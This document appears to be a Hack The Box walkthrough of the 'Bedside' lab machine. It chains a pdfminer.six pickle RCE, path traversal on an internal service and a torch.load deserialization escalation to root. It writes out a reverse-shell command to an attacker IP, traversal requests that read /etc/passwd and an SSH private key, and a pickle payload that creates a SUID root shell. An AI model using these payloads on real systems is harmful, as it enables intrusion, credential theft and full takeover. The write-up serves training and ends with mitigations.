---
title: "HTB Walkthrough: Bedside"
date: 2026-07-21
draft: false
description: "Full walkthrough of the Bedside machine on Hack The Box. Medium difficulty, Linux. Unauthenticated RCE on pdfminer.six (CVE-2025-64512) via uploading a malicious PDF with a Type0 font /Encoding path that points to a serialized pickle → shell as datawrangler inside a Docker container → LFI/Path Traversal on an internal service (port 3000) → theft of developer's SSH private key → privilege escalation via insecure PyTorch checkpoint deserialization (torch.load) in a restricted sudo script, exploiting a shared /datastore volume between container and host."
tags: ["HackTheBox", "Linux", "Medium", "pdfminer", "CVE-2025-64512", "RCE", "Pickle", "Deserialization", "Docker", "LFI", "PathTraversal", "PyTorch", "sudo", "PrivilegeEscalation", "writeups"]
categories: ["HTB Walkthroughs"]
series: ["HackTheBox CPTS"]
---

{{< lead >}}
Walkthrough for **Bedside** on Hack The Box. **Medium** difficulty, **Linux**. vhost fuzzing reveals `research.bedside.htb`, a file upload portal whose `X-Powered-By: pdfminer.six` header exposes the PDF processing library. **CVE-2025-64512** allows crafting a PDF with a Type0 font whose `/Encoding` field points (via URL-encoded path traversal) to a **previously uploaded serialized pickle**, achieving **RCE as `datawrangler`** inside a Docker container. From there, a **Path Traversal on an internal service** (port 3000) exposes `developer`'s SSH private key. On the host, `sudo -l` reveals `developer` can run `bedside_trainer.py` without a password — a script that calls **`torch.load()`** on the most recent checkpoint from `/datastore/checkpoints`, a shared volume writable from the container. Forging a checkpoint with `__reduce__` → `os.system(...)` and placing it via the container culminates in **RCE as root**.
{{< /lead >}}

{{< badge >}}HackTheBox{{< /badge >}}
{{< badge >}}Linux{{< /badge >}}
{{< badge >}}Medium{{< /badge >}}

---

## 🗺️ Machine Info

| Field          | Detail |
|----------------|--------|
| **Name**       | Bedside |
| **OS**         | Linux (Debian — host + Docker container) |
| **Difficulty** | Medium |
| **IP**         | 10.129.33.76 |
| **vhosts**     | `bedside.htb`, `research.bedside.htb` |
| **Techniques** | CVE-2025-64512 (pdfminer.six RCE) · pickle deserialization · Docker escape via shared volume · LFI/Path Traversal · PyTorch `torch.load()` unsafe deserialization · sudoers NOPASSWD |

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.33.76
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

```bash
echo "10.129.33.76 bedside.htb" >> /etc/hosts
nmap -sC -sV -p80 10.129.33.76
```

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.68
|_http-title: Bedside Clinic - bedside.htb
|_http-server-header: Apache/2.4.68 (Debian)
```

### 1.2 Subdomain Fuzzing (vhosts)

```bash
ffuf -u http://bedside.htb -H "Host: FUZZ.bedside.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -mc 200,301,302 -ac
```

```
research    [Status: 200, Size: 3152, Words: 313, Lines: 80, Duration: 42ms]
```

```bash
echo "10.129.33.76 research.bedside.htb" >> /etc/hosts
```

> **🔍 Key finding:** there is a `research.bedside.htb` subdomain hosting a **file upload portal** ("Bedside Research Portal"), designed for staff to upload X-rays, scans, and research documents for an AI training pipeline.

---

## 2. Upload Portal Analysis

The portal lists accepted formats:

```
Important Notice: Please only upload files in the accepted formats:
jpeg, jpg, png, bmp, tiff, dcm, pdf.
Collections can be uploaded as archives.
```

Uploading a minimal PNG, the response reveals something critical in its headers:

```bash
curl -s -F "uploadFile=@minimal.png" http://research.bedside.htb/ -v 2>&1 | grep -i powered
```

```
< X-Powered-By: pdfminer.six
```

> **🔍 Key finding — `X-Powered-By: pdfminer.six`:** the backend uses the Python library **`pdfminer.six`** to process uploaded files (text/metadata extraction from PDFs before feeding them into the AI pipeline).

The server also validates actual file content against the declared extension (not just `Content-Type`). PDFs are on the allowed list and accepted directly.

---

## 3. Vulnerability Identification — CVE-2025-64512

```
https://github.com/pdfminer/pdfminer.six/security/advisories/GHSA-wf5f-4jwr-ppcp
CVE-2025-64512
```

> **🧠 Vulnerability nature:** when processing a **Type0** font inside a PDF, `pdfminer.six` resolves the `/Encoding` field name to locate the corresponding CMap resource. That name is **not properly sanitized**: by encoding `/` as `#2F`, an attacker can craft a path pointing to an **arbitrary file already on the server**. `pdfminer.six` interprets that resource's contents as a **serialized (pickle) object** — if we control that file, we control code execution.

The attack is **two-stage**: first upload the payload (a compressed pickle containing the command), then upload a "trigger" PDF whose font's `/Encoding` path points to that payload.

---

## 4. Exploitation — Two-Stage RCE (CVE-2025-64512)

### 4.1 Generate Payload and Trigger PDF

```bash
python3 gen_payload.py \
  --path "/var/www/research.bedside.htb/uploads/payload4" \
  --command "bash -c 'bash -i >& /dev/tcp/10.10.14.211/4444 0>&1'" \
  --pdf-out trigger4.pdf --gz-out payload4.pickle.gz
```

```
[+] Trigger PDF written to:    trigger4.pdf
[+] Pickle payload written to: payload4.pickle.gz
[+] On the target, the pickle payload MUST end up saved at:
    /var/www/research.bedside.htb/uploads/payload4.pickle.gz
[+] Command that will run when the PDF is processed:
    bash -c 'bash -i >& /dev/tcp/10.10.14.211/4444 0>&1'
```

### 4.2 Upload the Serialized Payload

```bash
curl -s -F "uploadFile=@payload4.pickle.gz" http://research.bedside.htb/
```

```
<div class="message">File uploaded successfully: payload4.pickle.gz</div>
```

### 4.3 Upload the Trigger PDF

The PDF contains a Type0 font with the `/Encoding` field (URL-encoded) pointing to the payload:

```
/Encoding /#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fpayload4
```

```bash
curl -s -F "uploadFile=@trigger4.pdf" http://research.bedside.htb/
```

```
<div class="message">File uploaded successfully: trigger4.pdf</div>
```

> As soon as the backend processes `trigger4.pdf` with `pdfminer.six`, it resolves the `/Encoding` path, loads `payload4.pickle.gz`, and **deserializes** it — executing the embedded command.

### 4.4 Catching the Shell

```bash
nc -lnvp 4444
```

```
Connection received on 10.129.33.76 32912
datawrangler@data-wrangler:/app$ id
uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

### Stable Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm; stty rows 40 cols 150
```

---

## 5. Container Enumeration

```bash
ls -la /
```

```
-rwxr-xr-x  1 root root        0 Nov 11  2025 .dockerenv
drwxrwx---  8 datawrangler dataops 4096 Jul 13 13:00 datastore
```

```bash
mount | grep datastore
```

```
/dev/sda4 on /datastore type ext4 (rw,relatime,errors=remount-ro)
```

> **🔍 Key findings:** `.dockerenv` confirms we are inside a **Docker container**. `/datastore` is mounted from a **real block device** (`/dev/sda4`) — it is a **volume shared with the host**, writable by `datawrangler` (via `dataops` group).

---

## 6. LFI/Path Traversal on Internal Service (Port 3000)

```bash
curl -s --path-as-is "http://127.0.0.1:3000/../../../../etc/passwd"
```

```
root:x:0:0:root:/root:/bin/bash
...
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
```

> **🔍 Vulnerability identified:** the internal service on port 3000 does not sanitize request paths — **Path Traversal / LFI** allows reading any file accessible to its process.

```bash
curl -s --path-as-is "http://127.0.0.1:3000/../../../../home/developer/.ssh/id_rsa"
```

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
...
-----END OPENSSH PRIVATE KEY-----
```

### SSH Access as `developer`

```bash
chmod 600 developer_key
ssh -i developer_key developer@10.129.33.76
```

```
developer@bedside:~$ id
uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)
```

---

## 7. User Flag

```bash
cat ~/user.txt
```

> 🔑 User flag obtained.

---

## 8. Privilege Escalation Enumeration

```bash
sudo -l
```

```
User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

> ⚠️ The rule matches only the exact invocation, **without arguments**.

Reviewing `bedside_trainer.py`, its flow is:

1. Loads a dataloader from `/datastore/processed` (requires valid images).
2. `find_latest_checkpoint()` → takes the **most recent** `.pt` file from `/datastore/checkpoints`.
3. `CheckpointLoader` → calls **`torch.load()`** → **pickle deserialization**.

```bash
python3 -c "import torch; print(torch.__version__)"
```

```
2.5.0+cpu
```

> **🔍 Vulnerability identified:** in PyTorch versions **prior to 2.6**, `torch.load()` uses `weights_only=False` by default — allowing deserialization of **arbitrary Python objects via `pickle`**. If we control the most recent `.pt` in `/datastore/checkpoints` and the script runs as root via `sudo`, we control code execution as root.

**Exploitation path:**
- `developer` cannot write to `/datastore/checkpoints` directly (not in `dataops` group).
- `datawrangler` (container, `dataops` group) can write to `/datastore`.
- `/datastore` is a **shared volume** with the host → whatever is written from the container is visible to the host's root process.

---

## 9. Privilege Escalation — `torch.load()` Unsafe Deserialization

### Step 1 — Forge the Malicious Checkpoint (on host, as `developer`)

```python
# /tmp/mkckpt.py
import torch, os

class Evil:
    def __reduce__(self):
        return (os.system, ("cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash",))

torch.save({"model": Evil()}, "/tmp/checkpoint_epoch_999.pt")
```

```bash
python3 /tmp/mkckpt.py
```

> **🧠 Why this works:** `torch.save()` serializes the `Evil` object with `pickle`. By defining `__reduce__`, we instruct pickle what function and arguments to call upon deserialization — `os.system(...)`. When `bedside_trainer.py` calls `torch.load()`, Python will execute that command **before** the script checks the result's type.

### Step 2 — Serve the Checkpoint via HTTP from the Host

```bash
cd /tmp && python3 -m http.server 9001
```

### Step 3 — Download into the Container at the Shared Volume

```bash
# Inside the container (as datawrangler)
curl http://127.0.0.1:9001/checkpoint_epoch_999.pt \
  -o /datastore/checkpoints/checkpoint_epoch_999.pt
touch /datastore/checkpoints/checkpoint_epoch_999.pt
rm -f /datastore/processed/*.txt
```

### Step 4 — Place a Valid Image for the Dataloader

```python
# So MONAI doesn't fail with an empty processed/ directory
import struct, zlib

def chunk(tag, data):
    return struct.pack('>I', len(data)) + tag + data + \
           struct.pack('>I', zlib.crc32(tag+data) & 0xffffffff)

sig  = b'\x89PNG\r\n\x1a\n'
ihdr = chunk(b'IHDR', struct.pack('>IIBBBBB', 64, 64, 8, 0, 0, 0, 0))
raw  = (b'\x00' + bytes([128])*64) * 64
idat = chunk(b'IDAT', zlib.compress(raw))
iend = chunk(b'IEND', b'')

open('/datastore/processed/dummy.png', 'wb').write(sig + ihdr + idat + iend)
```

### Step 5 — Run the sudo Command (on host, as `developer`)

```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

```
INFO | Found checkpoint /datastore/checkpoints/checkpoint_epoch_999.pt,
      loading with CheckpointLoader (callable mode)...
Traceback (most recent call last):
  ...
TypeError: Expected state_dict to be dict-like, got <class 'int'>.
```

> **✅ The Traceback doesn't matter.** By the time the script checks the `state_dict`'s type, **deserialization has already completed** and the command has already run as root.

### Step 6 — Shell with EUID 0

```bash
/var/tmp/rootbash -p
```

```
rootbash-5.2# id
uid=1000(developer) gid=1000(developer) euid=0(root) groups=1000(developer),100(users)
```

---

## 10. Root Flag

```bash
cat /root/root.txt
```

> 🏁 Root flag obtained.

---

## 11. Summary and Lessons Learned

**Compromise chain:**

1. **Reconnaissance** → Nmap reveals SSH and HTTP. vhost fuzzing discovers `research.bedside.htb`.
2. **Information disclosure** → `X-Powered-By: pdfminer.six` header reveals the processing library.
3. **CVE-2025-64512** → PDF with a Type0 font whose `/Encoding` points (URL-encoded) to a previously uploaded serialized pickle. The backend deserializes it when processing the PDF → RCE as `datawrangler`.
4. **Container enumeration** → `.dockerenv` confirms Docker. `/datastore` is a shared volume mounted from `/dev/sda4`, writable by `dataops`.
5. **LFI on port 3000** → Unsanitized Path Traversal on the internal service → reads `/home/developer/.ssh/id_rsa`.
6. **SSH as `developer`** → User flag.
7. **sudo -l** → `NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py`.
8. **Script analysis** → `torch.load()` on the most recent `.pt` from `/datastore/checkpoints` without `weights_only=True` (PyTorch 2.5, pre-2.6).
9. **Malicious checkpoint** → Forged on host with `__reduce__` → `os.system(...)`, placed in `/datastore/checkpoints` from the container (via shared volume).
10. **sudo bedside_trainer.py** → deserializes checkpoint as root → `cp /bin/bash /var/tmp/rootbash && chmod 4755`.
11. **`/var/tmp/rootbash -p`** → `euid=0`. Root flag.

**What I learned from this machine:**

- **An `X-Powered-By` header can be as valuable as the service itself.** Exposing the internal processing library allowed precise CVE targeting. Removing or generalizing headers like `X-Powered-By` and `Server` is a trivial defensive control with high impact on attack surface.

- **CVE-2025-64512 illustrates that complex document parsers are first-class attack vectors.** PDF, DOCX, XLS: each implements resource-resolution schemes that, without name sanitization, enable path traversal into the filesystem. The problem isn't the format — it's failing to treat document metadata values as untrusted input. The principle of "never trust document data" applies to PDF content and its internal references alike.

- **Pickle deserialization is RCE by design.** There is no safe way to deserialize an arbitrary pickle. The only real preventive control is to never expose `pickle.loads()` (or `torch.load()` without `weights_only=True`) to data that a lower-privileged user can influence — even indirectly, as in this machine where the influence channel was a shared volume.

- **A shared volume between a container and host is a privilege channel when the processes consuming it run at different trust levels.** The container ran as `datawrangler` without privileges; the host ran `bedside_trainer.py` as root via `sudo`. The `datastore` volume was the bridge. Any architecture where an unprivileged process can write data that a privileged process later deserializes without validation is inherently insecure.

- **`torch.load()` without `weights_only=True` is equivalent to `pickle.loads()`.** PyTorch's decision to change the default behavior in version 2.6 was driven precisely by this class of attacks. In environments where checkpoints may come from not-fully-trusted sources (shared between teams, mounted in volumes, downloaded from registries), `weights_only=True` and validating file provenance (cryptographic signature, hash) are mandatory controls.

- **`sudoers` rules that invoke scripts deserializing external data create almost inevitable escalation paths.** The `NOPASSWD: python3 bedside_trainer.py` rule was irrevocable for `developer`. Any sudoers audit should cover not just what binary is allowed, but what that binary does with files it finds on the filesystem — especially if those files are accessible by lower-privileged entities.

**Mitigations:**

| Vector | Mitigation |
|--------|------------|
| CVE-2025-64512 — RCE in `pdfminer.six` via `/Encoding` | Update `pdfminer.six` to the patched version; process uploaded files in an isolated sandbox with no access to the server's filesystem |
| Upload validation based on extension/signature alone | Combine content validation with processing in an isolated environment; never assume "allowed format" implies "safe to process" |
| Path Traversal / LFI on internal service (port 3000) | Sanitize and normalize paths with `os.path.realpath` + prefix check; restrict to a web root directory |
| SSH private key readable by the internal service process | Minimal permissions (`600`) and isolate `$HOME` directories from service process access |
| `torch.load()` without `weights_only=True` on user-influenced data | Upgrade to PyTorch ≥ 2.6 and use `weights_only=True`; never load checkpoints whose provenance is not cryptographically validated when the loader has elevated privileges |
| Shared writable volume between container and host, consumed by root process | Separate volumes by trust level; validate artifact signatures/hashes before loading as root; prevent unprivileged processes from influencing data that privileged processes deserialize |
| `sudoers` NOPASSWD on a script that deserializes external data | Audit what the script does with filesystem data; apply least privilege; use a dedicated user for the trainer with read-only access to checkpoints |
